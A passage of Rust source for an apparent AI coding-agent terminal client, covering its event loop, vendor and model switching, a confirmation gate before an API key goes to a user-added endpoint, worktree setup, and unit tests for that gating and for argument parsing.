        // chosen, a model picked or a key given, whichever came last. Through
        // the same gate a typed first message goes through, so a vendor the
        // person added is still asked about before its key is sent.
        if let Some(task) = take_queued(
            &mut queued,
            agent.is_none() && !ever_started && awaiting.is_none(),
            ui.facts().can_take_a_turn(),
        ) {
            ui.push(Entry::Note { text: "starting on the task it was given".to_owned() });
            match vendor_in_force(&assembly.provider) {
                Some(vendor) if !may_send_unasked(&vendor, &confirmed) => {
                    awaiting = Some(Awaiting::Start(task));
                    ui.ask_endpoint(vendor);
                }
                _ => match start(&mut assembly, &reporter, &task, ui.mode_handle(), &confirmed) {
                    Ok(a) => {
                        agent = Some(a);
                        ever_started = true;
                    }
                    Err(e) => ui.answer(format!("no turn was taken: {e}")),
                },
            }
        }
        if !ever_started {
            let now = ui.waiting_on_setup();
            if let Some(report) = artm_agent::report::setup(told_setup, now) {
                told_setup = now;
                // Said in the transcript, as the driver says a failed report.
                let asides = asides.clone();
                reporter.report_later(report, move |e| {
                    let _ = asides.send(Update::Entry(Entry::Note {
                        text: format!("could not tell artm what this agent is doing: {e}"),
                    }));
                });
            }
        }
        if ui.needs_draw() {
            ui.draw(backend)?;
        }
        // Two things to wait for: the loop, and the keyboard. The keyboard is
        // polled on a tick rather than through an async descriptor because the
        // tick is needed anyway — `SIGWINCH` wants `unsafe`, which this
        // workspace forbids outside artm-pty, so the terminal's size is
        // re-measured instead — and ten polls a second while a model thinks
        // cost nothing anybody can measure.
        tokio::select! {
            biased;
            Some(update) = async {
                match &mut agent {
                    Some(a) => a.updates.recv().await,
                    None => std::future::pending().await,
                }
            } => {
                let ended = matches!(update, Update::Ended);
                if let Update::State(state) = &update {
                    last = *state;
                    // A turn in flight is the one thing with a clock on it. It
                    // starts when the state becomes one that is working and
                    // stops when it becomes one that is not -- so a run that
                    // comes back to the user keeps no stale duration beside a
                    // question it is waiting on the answer to.
                    turn_started = match state {
                        TaskState::Working | TaskState::Starting => {
                            Some(turn_started.unwrap_or_else(std::time::Instant::now))
                        }
                        _ => None,
                    };
                }
                // A command that has just finished is the moment the worktree
                // is most likely to have changed, and the moment a person is
                // most likely to be looking.
                if matches!(update, Update::Running(None)) {
                    let _ = nudge.send(());
                }
                ui.apply(update);
                if ended {
                    agent = None;
                }
            }
            Some(update) = changes.recv() => {
                ui.apply(update);
            }
            Some(update) = aside.recv() => {
                ui.apply(update);
            }
            _ = ticker.tick() => {
                // The spinner's clock. It only marks the screen dirty while
                // there is something in motion, so an idle interface still
                // composes an identical frame and still writes nothing --
                // `Ui::tick` is where that is argued.
                ui.tick();
                ui.set_elapsed(turn_started.map(|at| at.elapsed()));
                if readable(tty)? {
                    let n = read(tty, &mut buf)?;
                    if n == 0 {
                        // The terminal has gone. The agent's shell dies with
                        // this process, which is what `die_with_parent` in the
                        // sandbox profile is for.
                        return Ok(last);
                    }
                    let mut events = Vec::new();
                    decoder.feed(&buf[..n], &mut events);
                    for event in events {
                        match event {
                            artm_term::InputEvent::Key(key) => {
                                match ui.key(key) {
                                    Action::Send(Control::Answer(text)) => match &agent {
                                        Some(a) => {
                                            let _ = a.control.send(Control::Answer(text));
                                        }
                                        None if ever_started => ui.push(Entry::Note {
                                            text: "this agent has stopped; ^D to leave".to_owned(),
                                        }),
                                        None if !ui.facts().can_take_a_turn() => {
                                            let why =
                                                ui.facts().why_no_turn().unwrap_or_default();
                                            ui.push(Entry::You { text: text.clone() });
                                            ui.push(Entry::Note {
                                                text: format!("no turn to take: {why}"),
                                            });
                                        }
                                        None => {
                                            ui.set_task(text.clone());
                                            ui.push(Entry::You { text: text.clone() });
                                            match vendor_in_force(&assembly.provider) {
                                                // The last gate before a key
                                                // leaves: every path above
                                                // should have asked already,
                                                // and if one did not, this is
                                                // where it is caught.
                                                Some(vendor)
                                                    if !may_send_unasked(&vendor, &confirmed) =>
                                                {
                                                    awaiting = Some(Awaiting::Start(text));
                                                    ui.ask_endpoint(vendor);
                                                }
                                                _ => match start(
                                                    &mut assembly,
                                                    &reporter,
                                                    &text,
                                                    ui.mode_handle(),
                                                    &confirmed,
                                                ) {
                                                    Ok(a) => {
                                                        agent = Some(a);
                                                        ever_started = true;
                                                    }
                                                    Err(e) => ui.answer(format!(
                                                        "no turn was taken: {e}"
                                                    )),
                                                },
                                            }
                                        }
                                    },
                                    Action::Send(c) => match (&agent, c) {
                                        (Some(a), c) => {
                                            let _ = a.control.send(c);
                                        }
                                        // The four commands the loop owns are
                                        // forwarded, and with no loop to
                                        // forward them to they used to go
                                        // nowhere in silence -- a `/clear`
                                        // that did nothing and said nothing is
                                        // a `/clear` the user retypes.
                                        (None, Control::Command(command, _)) => {
                                            ui.answer(format!(
                                                "/{} acts on a run, and this agent has no run \
                                                 yet. {}",
                                                command.name(),
                                                ui.facts().why_no_turn().map_or_else(
                                                    || "Say what it is for and it starts."
                                                        .to_owned(),
                                                    |why| format!("And {why}."),
                                                )
                                            ));
                                        }
                                        // `^C` with nothing running is not news.
                                        (None, _) => {}
                                    },
                                    Action::Approve(yes) => {
                                        if let Some(a) = &agent {
                                            let _ = a.approve.send(yes);
                                        }
                                    }
                                    Action::SetModel(model) => {
                                        // A provider is built once, inside the
                                        // task that owns the run, so a model
                                        // cannot be changed under a turn that
                                        // is already in flight. Saying so beats
                                        // accepting it and asking the old one.
                                        if agent.is_some() {
                                            ui.push(Entry::Note {
                                                text: format!(
                                                    "this agent is already talking to {}; a \\
                                                     model cannot be changed mid-run",
                                                    assembly.provider.model
                                                ),
                                            });
                                        } else {
                                            assembly.provider.model = model.id().to_owned();
                                            ui.model_changed(model);
                                            // Kept, as the vendor is: a model
                                            // is chosen once, not every start.
                                            if let Err(e) = artm_config::record_model(
                                                &paths.provider_file(),
                                                model.id(),
                                            ) {
                                                ui.answer(format!(
                                                    "this session uses {}, but it was not \
                                                     written down, so the next start will \
                                                     ask again: {e}",
                                                    model.id()
                                                ));
                                            }
                                        }
                                    }
                                    Action::SetVendor { vendor } => {
                                        // The same refusal `/model` makes, for
                                        // the same reason: the provider is
                                        // built inside the task that owns the
                                        // run, so a vendor cannot be changed
                                        // under a turn in flight.
                                        if agent.is_some() {
                                            ui.push(Entry::Note {
                                                text: format!(
                                                    "this agent is already talking to {}; \
                                                     a vendor cannot be changed mid-run",
                                                    ui.facts().endpoint
                                                ),
                                            });
                                        } else if !may_send_unasked(&vendor, &confirmed) {
                                            // Nothing is switched, so nothing
                                            // is sent, until the person has
                                            // seen where the key would go.
                                            awaiting = Some(Awaiting::Switch);
                                            ui.ask_endpoint(vendor);
                                        } else if let Err(e) = apply_switch(
                                            &mut ui,
                                            &mut assembly,
                                            &paths,
                                            &mut vendor_id,
                                            &asides,
                                            vendor,
                                            true,
                                        ) {
                                            ui.answer(format!("the vendor was not changed: {e}"));
                                        }
                                    }
                                    Action::ConfirmEndpoint { vendor, yes } => {
                                        let waiting = awaiting.take();
                                        if !yes {
                                            // A staged edit is already off
                                            // the disk; say so, so "no" is
                                            // seen to have undone it.
                                            let undone = if matches!(waiting, Some(Awaiting::Edit(_))) {
                                                format!(
                                                    " and {} is as it was",
                                                    paths.provider_file().display()
                                                )
                                            } else {
                                                String::new()
                                            };
                                            ui.answer(format!(
                                                "nothing was sent to {}; this agent stays on {}{undone}",
                                                vendor.base_url,
                                                ui.facts().endpoint
                                            ));
                                        } else {
                                            confirmed.insert(Destination::of(&vendor));
                                            match waiting {
                                                Some(Awaiting::Switch) if agent.is_some() => {
                                                    ui.answer(format!(
                                                        "{} is confirmed for this session, but \
                                                         this agent is already talking to {}; \
                                                         a vendor cannot be changed mid-run",
                                                        vendor.base_url,
                                                        ui.facts().endpoint
                                                    ));
                                                }
                                                Some(Awaiting::Switch) => {
                                                    if let Err(e) = apply_switch(
                                                        &mut ui,
                                                        &mut assembly,
                                                        &paths,
                                                        &mut vendor_id,
                                                        &asides,
                                                        vendor,
                                                        true,
                                                    ) {
                                                        ui.answer(format!(
                                                            "the vendor was not changed: {e}"
                                                        ));
                                                    }
                                                }
                                                Some(Awaiting::Edit(edited)) => {
                                                    commit_edit(
                                                        &mut ui,
                                                        &mut assembly,
                                                        &paths,
                                                        &mut vendor_id,
                                                        &asides,
                                                        agent.is_some(),
                                                        *edited,
                                                    );
                                                }
                                                Some(Awaiting::Start(task)) => {
                                                    match start(
                                                        &mut assembly,
                                                        &reporter,
                                                        &task,
                                                        ui.mode_handle(),
                                                        &confirmed,
                                                    ) {
                                                        Ok(a) => {
                                                            agent = Some(a);
                                                            ever_started = true;
                                                        }
                                                        Err(e) => ui.answer(format!(
                                                            "no turn was taken: {e}"
                                                        )),
                                                    }
                                                }
                                                None => {}
                                            }
                                        }
                                    }
                                    Action::EditVendors(change) => {
                                        match edit_vendors(&assembly, &paths, &change) {
                                            Ok(edited) => {
                                                let was = ui.facts().vendor.clone();
                                                if edit_needs_confirming(
                                                    was.as_ref(),
                                                    edited.in_force.as_ref(),
                                                    &confirmed,
                                                ) {
                                                    // A change that moves the
                                                    // key is staged: off the
                                                    // disk and out of the
                                                    // configuration until the
                                                    // person has seen where it
                                                    // would go.
                                                    match edited.undo(&paths) {
                                                        Ok(()) => {
                                                            let vendor = edited
                                                                .in_force
                                                                .clone()
                                                                .expect("needs confirming");
                                                            ui.answer(format!(
                                                                "{} would send this agent's key \
                                                                 somewhere this session has not \
                                                                 confirmed, so nothing is written \
                                                                 until you answer",
                                                                vendor.id
                                                            ));
                                                            awaiting = Some(Awaiting::Edit(
                                                                Box::new(edited),
                                                            ));
                                                            ui.ask_endpoint(vendor);
                                                        }
                                                        Err(e) => ui.answer(format!(
                                                            "that change needs confirming, and \
                                                             {} could not be put back while it \
                                                             waits, so this agent has not been \
                                                             pointed at it: {e}",
                                                            paths.provider_file().display()
                                                        )),
                                                    }
                                                } else {
                                                    for note in &edited.notes {
                                                        ui.answer(note.clone());
                                                    }
                                                    let moved = edited.in_force.clone().filter(|v| {
                                                        was.as_ref()
                                                            .is_none_or(|was| reaches_differently(was, v))
                                                    });
                                                    assembly.provider = edited.next;
                                                    ui.set_catalogue(edited.catalogue);
                                                    if let Some(vendor) = moved {
                                                        repoint(
                                                            &mut ui,
                                                            &mut assembly,
                                                            &paths,
                                                            &mut vendor_id,
                                                            &asides,
                                                            agent.is_some(),
                                                            vendor,
                                                        );
                                                    }
                                                }
                                            }
                                            Err(e) => ui.answer(format!(
                                                "the vendors were not changed: {e}"
                                            )),
                                        }
                                    }
                                    Action::PickModel { vendor } => {
                                        match ui.catalogue().find(&vendor).cloned() {
                                            // The vendor in force is confirmed
                                            // by construction; this is for one
                                            // that is not, should a path ever
                                            // name it.
                                            Some(vendor) if !may_send_unasked(&vendor, &confirmed) => {
                                                ui.answer(format!(
                                                    "{} was not asked: it is an entry you added, \
                                                     and `/vendor {}` asks before its key is sent",
                                                    vendor.id, vendor.id
                                                ));
                                            }
                                            Some(vendor) => {
                                                tokio::spawn(pick_model(
                                                    vendor,
                                                    paths.clone(),
                                                    asides.clone(),
                                                ));
                                            }
                                            None => ui.answer(format!(
                                                "{vendor} is no longer in the catalogue: \
                                                 `/vendor` lists what is"
                                            )),
                                        }
                                    }
                                    Action::ListModels { vendor } => {
                                        // Spawned rather than awaited: a turn
                                        // may be in flight, the keyboard has
                                        // to stay live, and the slowest vendor
                                        // must not decide how long a keystroke
                                        // takes. The catalogue and the paths
                                        // are cloned into it because the task
                                        // outlives this match arm.
                                        tokio::spawn(list_models(
                                            ui.catalogue().clone(),
                                            vendor,
                                            confirmed.clone(),
                                            paths.clone(),
                                            asides.clone(),
                                        ));
                                    }
                                    Action::Credential { secret, save } => {
                                        let note = accept_credential(
                                            &mut assembly,
                                            &paths,
                                            &vendor_id,
                                            &secret,
                                            save,
                                        );
                                        // `secret` is dropped here and is in
                                        // nothing else: not an entry, not the
                                        // note, not the composer, not a log.
                                        drop(secret);
                                        match note {
                                            Ok(where_it_went) => {
                                                ui.credential_resolved(where_it_went);
                                                // The key was the step before
                                                // the model, so the model is
                                                // the one after it.
                                                let next = ui
                                                    .facts()
                                                    .vendor
                                                    .clone()
                                                    .filter(|_| {
                                                        ui.facts().chosen.vendor
                                                            && !ui.facts().chosen.model
                                                    });
                                                if let Some(vendor) = next {
                                                    tokio::spawn(pick_model(
                                                        vendor,
                                                        paths.clone(),
                                                        asides.clone(),
                                                    ));
                                                }
                                                ui.push(Entry::Note {
                                                    text: ui.facts().why_no_turn().map_or_else(
                                                        || "credential accepted - say what \
                                                            this agent should do"
                                                            .to_owned(),
                                                        |why| {
                                                            format!("credential accepted; {why}")
                                                        },
                                                    ),
                                                });
                                            }
                                            Err(e) => ui.push(Entry::Note {
                                                text: format!("that credential was not used: {e}"),
                                            }),
                                        }
                                    }
                                    // No key marks anything today, so this is
                                    // reachable only if one ever does. Answered
                                    // rather than ignored, because an arm that
                                    // silently drops a copy is how a binding
                                    // added later appears to do nothing.
                                    Action::Copy(text) => {
                                        let said = copy(backend, clipboard.as_mut(), &text)?;
                                        ui.note(said);
                                    }
                                    Action::Diff => {
                                        let w = &ui.facts().workspace;
                                        tokio::spawn(show_diff(
                                            w.path.clone(),
                                            w.repo.clone(),
                                            asides.clone(),
                                        ));
                                    }
                                    Action::Quit => return Ok(last),
                                    Action::Handled | Action::Ignored => {}
                                }
                            }
                            artm_term::InputEvent::Paste(bytes) => {
                                ui.paste(&String::from_utf8_lossy(&bytes));
                            }
                            // Select a line and it is copied. The interface
                            // decides what was marked; this hands the text to
                            // the terminal, because the clipboard is the
                            // terminal's and `OSC 52` is how a program that is
                            // not the terminal reaches it.
                            artm_term::InputEvent::Mouse(m) => {
                                if let Action::Copy(text) = ui.mouse(m) {
                                    let said = copy(backend, clipboard.as_mut(), &text)?;
                                    ui.note(said);
                                }
                            }
                            // The terminal answering what kind of terminal it
                            // is, asked for in the enter sequences and pushed
                            // again whenever the user changes their theme. It
                            // never reaches the interface as an event; it
                            // changes the palette the interface draws with.
                            ref event @ (artm_term::InputEvent::Appearance(_)
                            | artm_term::InputEvent::Background(_)) => {
                                appearance.observe(event);
                                ui.set_appearance(appearance.appearance());
                            }
                            // A focus change, or bytes nothing recognised: a
                            // chat has nothing to do with either, and
                            // forwarding them nowhere is the whole of the
                            // handling they need.
                            _ => {}
                        }
                    }
                }
                let now = measure()?;
                if now != size {
                    size = now;
                    ui.resize(now);
                    backend.resize(now);
                }
            }
        }
    }
}

/// Fork this process's one agent and drive it.
///
/// Everything fallible that does not need a child has already happened, which
/// is why the only thing that can go wrong in the task is the fork itself — and
/// that arrives in the chat as artm admitting it, rather than as a process that
/// vanished.
/// The task held back from the command line, once it can be started: when
/// nothing has started yet and nothing is being asked (`idle`), and a turn can
/// be taken (`ready`). Taken at most once.
fn take_queued(queued: &mut Option<String>, idle: bool, ready: bool) -> Option<String> {
    if idle && ready { queued.take() } else { None }
}

fn start(
    assembly: &mut Assembly,
    reporter: &Reporter,
    task: &str,
    mode: artm_agent::mode::Shared,
    confirmed: &Confirmed,
) -> Result<Agent> {
    // The provider is built inside the task from `assembly.provider`, and the
    // first thing it does is send the key. So this is the one place every turn
    // passes through, and the one check that holds whatever path led here.
    // Before `ctl` is taken, so a refusal leaves the agent able to start.
    if let Some(vendor) = vendor_in_force(&assembly.provider)
        && !may_send_unasked(&vendor, confirmed)
    {
        return Err(Error::Unsupported(format!(
            "{} at {} has not been confirmed this session, so no key is sent there",
            vendor.id, vendor.base_url
        )));
    }
    // Also before `ctl` is taken, for the same reason.
    if assembly.credential.is_none() && artm_run::settings::needs_a_credential(&assembly.provider) {
        return Err(artm_core::Error::Missing(
            "this agent has no credential, so it cannot take a turn. `/key` takes one; \
             `/vendor` lists what artm can reach."
                .to_owned(),
        ));
    }
    let ctl = assembly.ctl.take().ok_or_else(|| {
        Error::Unsupported(
            "this process has already started its agent; one artm-agent is one agent".to_owned(),
        )
    })?;
    let (control, control_rx) = mpsc::unbounded_channel();
    let (updates_tx, updates) = mpsc::unbounded_channel();
    let (approve, approvals) = mpsc::unbounded_channel();

    let reporter = reporter.clone();
    let task = task.to_owned();
    let settings = assembly.settings.clone();
    let provider_config = assembly.provider.clone();
    // `None` is only acceptable for a vendor the catalogue says wants no key,
    // which is a local server: `artm_run::settings::build_provider` takes an
    // `Option` for exactly that case, and refuses it itself on the Anthropic
    // wire. Refused here as well as there because here is where the message
    // can name what to do about it.
    let credential = assembly.credential.clone();
    let plan = assembly.plan.clone();
    let spec = assembly.spec.clone();
    let run_id = assembly.run_id;
    let run_dir = assembly.run_dir.clone();
    let resumed = assembly.resumed.take();
    let size = assembly.size;

    tokio::task::spawn_local(async move {
        let updates = updates_tx;
        let outcome = async {
            use artm_pty::PtySupervisor as _;
            let mut sup = artm_pty::LinuxPtySupervisor::new();
            let mut pty = artm_pty::PtyConfig::new(spec.program()?.clone(), &spec.host_cwd, size);
            pty.argv = spec.argv.clone();
            pty.env = spec.host_env.clone();
            let handle = sup.spawn(&pty)?;
            let shell = artm_shell::AgentShell::attach(&sup, handle, plan);
            let driver = artm_shell::ShellDriver::attach(
                &sup,
                shell,
                ctl,
                artm_shell::DriverConfig::default(),
            )?;
            let mut side = artm_run::DriverShell::new(driver, sup);
            side.wait_until_ready(READY_TIMEOUT).await?;

            let shape = Shape::default();
            // The same chooser `artmd` uses, so a daemon and a bare agent
            // cannot disagree about what a configuration means.
            let provider =
                artm_run::settings::build_provider(&provider_config, credential, run_id.raw())?;
            // A resumed run arrives with its conversation and its transcript
            // already open, so neither is built here. `run_for` is for a run
            // that is starting; this one is carrying on.
            let resuming = resumed.is_some();
            let mut run = match resumed {
                Some(r) => r.run,
                None => {
                    artm_agent::driver::run_for(run_id, settings, &mode.get().wrap(&task), shape)
                }
            };

            // ADR-0040: the conversation is written down as it grows, in the
            // run directory, and the run appends to it on every push. The
            // model comes from the provider rather than from the configuration
            // so that the header names what is actually about to be called.
            //
            // A transcript that cannot be created does not stop the agent. The
            // run would work; what it would lose is the ability to come back
            // after a restart, and that is a sentence in the chat rather than a
            // reason to refuse a task the person just typed.
            //
            // Only for a fresh run: a resumed one already has its transcript
            // open for append, and `begin` would refuse an existing file
            // anyway -- `create_new` is what stops two runs sharing one.
            match if resuming {
                Ok(None)
            } else {
                artm_run::RunTranscript::begin(&run_dir, provider.model(), run.conversation())
                    .map(Some)
            } {
                Ok(None) => {}
                Ok(Some(transcript)) => run.attach_transcript(transcript),
                Err(e) => {
                    let _ = updates.send(Update::Entry(Entry::Note {
                        text: format!(
                            "this run is not being written down, so it cannot be recovered: {e}"
                        ),
                    }));
                }
            }

            let gate = Some(artm_agent::driver::Gate { mode, approvals });
            let harness = Harness { run, provider, shell: side, shape, gate };
            harness.run(&reporter, control_rx, &updates).await;
            Ok::<(), Error>(())
        }
        .await;
        if let Err(e) = outcome {
            let _ = updates.send(Update::Failed(e.to_string()));
            let _ = updates.send(Update::Ended);
        }
    });
    Ok(Agent { control, updates, approve })
}

/// Where artm would put this agent's worktree, made.
fn make_worktree(
    loaded: &artm_config::Loaded,
    repo: &std::path::Path,
    branch: &str,
) -> Result<PathBuf> {
    use artm_worktree::GitBackend as _;
    let cfg = &loaded.config.worktree;
    let root = cfg.root.clone().unwrap_or_else(|| loaded.paths.worktree_root());
    let name =
        repo.file_name().map_or_else(|| "artm".to_owned(), |n| n.to_string_lossy().into_owned());
    let path = artm_worktree::worktree::worktree_path(&cfg.path_template, &root, &name, branch)?;
    let git = artm_worktree::worktree::GitCli::new();
    git.list_worktrees(repo).map_err(|e| {
        Error::Unsupported(format!(
            "an agent works in a worktree of its own, and {} is not a git repository artm can \
             use: {e}. `--no-worktree` runs it here instead.",
            repo.display()
        ))
    })?;
    if !path.exists() {
        git.add_worktree(repo, &path, branch, Some(&cfg.default_from))?;
    }
    Ok(path)
}

/// The directory every worktree artm makes lands under, when the configured
/// template puts them there — `None` when a custom template places them
/// elsewhere, so the resume check does not refuse what `make_worktree` made.
fn artm_worktree_root(loaded: &artm_config::Loaded) -> Option<PathBuf> {
    let cfg = &loaded.config.worktree;
    let root = cfg.root.clone().unwrap_or_else(|| loaded.paths.worktree_root());
    let probe =
        artm_worktree::worktree::worktree_path(&cfg.path_template, &root, "name", "branch").ok()?;
    probe.starts_with(&root).then_some(root)
}

/// The branch a nameless agent works on.
fn default_branch(loaded: &artm_config::Loaded) -> String {
    let _ = loaded;
    format!("artm/agent-{}", std::process::id())
}

fn measure() -> Result<Size> {
    let ws = rustix::termios::tcgetwinsize(rustix::stdio::stdin()).map_err(io)?;
    if ws.ws_col == 0 || ws.ws_row == 0 {
        return Ok(Size::new(80, 24));
    }
    Ok(Size::new(ws.ws_col, ws.ws_row))
}

fn readable(fd: std::os::fd::BorrowedFd<'_>) -> Result<bool> {
    use rustix::event::{PollFd, PollFlags, Timespec, poll};
    let mut fds = [PollFd::new(&fd, PollFlags::IN)];
    match poll(&mut fds, Some(&Timespec { tv_sec: 0, tv_nsec: 0 })) {
        Ok(0) => Ok(false),
        Ok(_) => Ok(!fds[0].revents().is_empty()),
        Err(rustix::io::Errno::INTR) => Ok(false),
        Err(e) => Err(io(e)),
    }
}

fn read(fd: std::os::fd::BorrowedFd<'_>, buf: &mut [u8]) -> Result<usize> {
    match rustix::io::read(fd, buf) {
        Ok(n) => Ok(n),
        Err(rustix::io::Errno::INTR | rustix::io::Errno::AGAIN) => Ok(0),
        Err(e) => Err(io(e)),
    }
}

/// A duplicate of a descriptor, close-on-exec, as this workspace requires of
/// every descriptor it keeps.
fn dup(fd: std::os::fd::BorrowedFd<'_>) -> Result<std::os::fd::OwnedFd> {
    rustix::io::fcntl_dupfd_cloexec(fd, 0).map_err(io)
}

fn io(e: rustix::io::Errno) -> Error {
    Error::Io(std::io::Error::from(e))
}

#[cfg(test)]
mod endpoint_tests {
    use super::{
        Cli, Confirmed, Destination, edit_needs_confirming, may_send_unasked, restore, take_queued,
    };
    use artm_provider::{Vendor, Wire};
    use clap::Parser as _;

    /// `--task` is one argument whatever it holds, which is the form a
    /// `[[harness]]`'s `task_args` hands over; it cannot be given twice over
    /// by also writing the task as words.
    #[test]
    fn a_task_flag_is_one_argument_even_when_it_looks_like_a_flag() {
        let cli = Cli::try_parse_from(["artm-agent", "--no-worktree", "--task", "--fix the build"])
            .expect("parses");
        assert_eq!(cli.task_flag.as_deref(), Some("--fix the build"));
        assert!(cli.no_worktree);
        assert!(Cli::try_parse_from(["artm-agent", "--task", "a", "b"]).is_err(), "one or other");
        let words = Cli::try_parse_from(["artm-agent", "fix", "it"]).expect("parses");
        assert_eq!((words.task_flag, words.task.join(" ")), (None, "fix it".to_owned()));
    }

    /// `--vendor`, `--model` and `--effort` parse as the multiplexer hands
    /// them over; an effort that is not a level is refused by the parser.
    #[test]
    fn the_provider_flags_parse() {
        let cli = Cli::try_parse_from([
            "artm-agent",
            "--vendor",
            "groq",
            "--model",
            "some/open-id",
            "--effort",
            "xhigh",
            "--task",
            "fix it",
        ])
        .expect("parses");
        assert_eq!(cli.vendor.as_deref(), Some("groq"));
        assert_eq!(cli.model.as_deref(), Some("some/open-id"));
        assert_eq!(cli.effort, Some(artm_config::EffortLevel::XHigh));
        assert_eq!(cli.task_flag.as_deref(), Some("fix it"));
        assert!(Cli::try_parse_from(["artm-agent", "--effort", "extreme"]).is_err());
        let bare = Cli::try_parse_from(["artm-agent"]).expect("parses");
        assert_eq!((bare.vendor, bare.model, bare.effort), (None, None, None));
    }

    /// A task from the command line waits for setup, starts the moment a turn
    /// can be taken, and starts once.
    #[test]
    fn a_held_task_starts_once_setup_is_done_and_only_once() {
        let mut queued = Some("fix it".to_owned());
        assert_eq!(take_queued(&mut queued, true, false), None, "no vendor yet");
        assert_eq!(take_queued(&mut queued, false, true), None, "something is being asked");
        assert_eq!(take_queued(&mut queued, true, true).as_deref(), Some("fix it"));
        assert_eq!(take_queued(&mut queued, true, true), None, "once");
    }

    /// artm's own table never asks; an entry the user added asks until this
    /// session has confirmed that entry *at that URL*; an entry that wants no
    /// key has nothing to send.
    #[test]
    fn only_an_unconfirmed_endpoint_the_user_added_is_asked_about() {
        let mut confirmed = Confirmed::new();
        let catalogue = artm_provider::Catalogue::builtin();
        let builtin = catalogue.iter().find(|v| v.needs_key).expect("a built-in with a key");
        assert!(may_send_unasked(builtin, &confirmed), "a built-in never asks");

        let added = Vendor::config("mine", "http://203.0.113.9/v1", Wire::OpenAi)
            .with_env(["OPENAI_API_KEY".to_owned()]);
        assert!(!may_send_unasked(&added, &confirmed), "an added entry asks");
        confirmed.insert(Destination::of(&added));
        assert!(may_send_unasked(&added, &confirmed), "once");

        let moved = Vendor::config("mine", "http://198.51.100.7/v1", Wire::OpenAi)
            .with_env(["OPENAI_API_KEY".to_owned()]);
        assert!(!may_send_unasked(&moved, &confirmed), "a new URL is a new question");

        let local = Vendor::config("ollama-here", "http://127.0.0.1:11434/v1", Wire::OpenAi);
        assert!(may_send_unasked(&local, &confirmed), "no key, nothing to send");
    }

    /// A "yes" is to one key at one place over one wire: changing `key=` on a
    /// confirmed entry sends a different secret, and is asked about again.
    #[test]
    fn a_new_key_or_wire_on_a_confirmed_entry_is_a_new_question() {
        let mut confirmed = Confirmed::new();
        let added = Vendor::config("mine", "http://203.0.113.9/v1", Wire::OpenAi)
            .with_env(["MY_KEY".to_owned()]);
        confirmed.insert(Destination::of(&added));
        assert!(may_send_unasked(&added, &confirmed));

        let rekeyed = Vendor::config("mine", "http://203.0.113.9/v1", Wire::OpenAi)
            .with_env(["OPENAI_API_KEY".to_owned()]);
        assert!(!may_send_unasked(&rekeyed, &confirmed), "another key is another question");

        let rewired = Vendor::config("mine", "http://203.0.113.9/v1", Wire::Anthropic)
            .with_env(["MY_KEY".to_owned()]);
        assert!(!may_send_unasked(&rewired, &confirmed), "another wire is another question");
    }

    /// An edit to the vendor in force waits for a "yes" exactly when it moves
    /// the key somewhere unconfirmed -- including when only `key=` changed,
    /// and including the first time a vendor in force appears.
    #[test]
    fn an_edit_that_moves_the_key_is_staged_until_confirmed() {
        let mut confirmed = Confirmed::new();
        let was = Vendor::config("mine", "http://203.0.113.9/v1", Wire::OpenAi)
            .with_env(["MY_KEY".to_owned()]);
        confirmed.insert(Destination::of(&was));

        let moved = Vendor::config("mine", "http://198.51.100.7/v1", Wire::OpenAi)
            .with_env(["MY_KEY".to_owned()]);
        assert!(edit_needs_confirming(Some(&was), Some(&moved), &confirmed));

        let rekeyed = Vendor::config("mine", "http://203.0.113.9/v1", Wire::OpenAi)
            .with_env(["OTHER_KEY".to_owned()]);
        assert!(edit_needs_confirming(Some(&was), Some(&rekeyed), &confirmed));

        let relabelled = was.clone();
        assert!(!edit_needs_confirming(Some(&was), Some(&relabelled), &confirmed), "same place");
        assert!(!edit_needs_confirming(Some(&was), None, &confirmed), "not the vendor in force");
        assert!(edit_needs_confirming(None, Some(&moved), &confirmed), "nothing was in force");

        // Once said yes to, the same edit goes straight through.
        confirmed.insert(Destination::of(&moved));
        assert!(!edit_needs_confirming(Some(&was), Some(&moved), &confirmed));
    }

    /// Undoing a staged edit puts `provider.toml` back byte for byte, or takes
    /// it away when there was none -- so a declined endpoint is never what the
    /// next launch reads, and trusts, as the vendor in force.
    #[test]
    fn a_staged_edit_is_undone_byte_for_byte() {
        let dir = std::env::temp_dir().join(format!(
            "artm-agent-restore-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map_or(0, |d| d.as_nanos())
        ));
        std::fs::create_dir_all(&dir).expect("scratch dir");
        let file = dir.join("provider.toml");
        std::fs::write(&file, b"[provider]\nvendor = \"mine\"\n").expect("write");
        std::fs::write(&file, b"changed").expect("write");
        restore(&file, Some(b"[provider]\nvendor = \"mine\"\n")).expect("restore");
        assert_eq!(std::fs::read(&file).expect("read"), b"[provider]\nvendor = \"mine\"\n");

        restore(&file, None).expect("remove");
        assert!(!file.exists());
        restore(&file, None).expect("already gone is fine");
        let _ = std::fs::remove_dir(&dir);
    }
}

#[cfg(test)]
mod copy_note_tests {
    use super::copy_note;
    use artm_term::clipboard::{Copied, Handoff};

    /// A few words, whatever happened -- the status row has one line.
    #[test]
    fn a_copy_is_reported_in_a_few_words() {
        let handed = Handoff::Handed { bytes: 5, via: "wl-copy".to_owned() };
        assert_eq!(copy_note("hello", Copied::Sent(5), &handed), "copied 5 chars");
        assert_eq!(
            copy_note("a\nb\nc", Copied::Sent(5), &Handoff::None),
            "copied 3 lines (unconfirmed)"
        );
        assert_eq!(copy_note("", Copied::Nothing, &Handoff::None), "nothing selected");
        let failed = Handoff::Failed { via: "xclip".to_owned(), why: "a long reason".to_owned() };
        let said = copy_note("x", Copied::Sent(1), &failed);
        assert!(said.contains("xclip") && said.len() < 50, "{said}");
    }
}
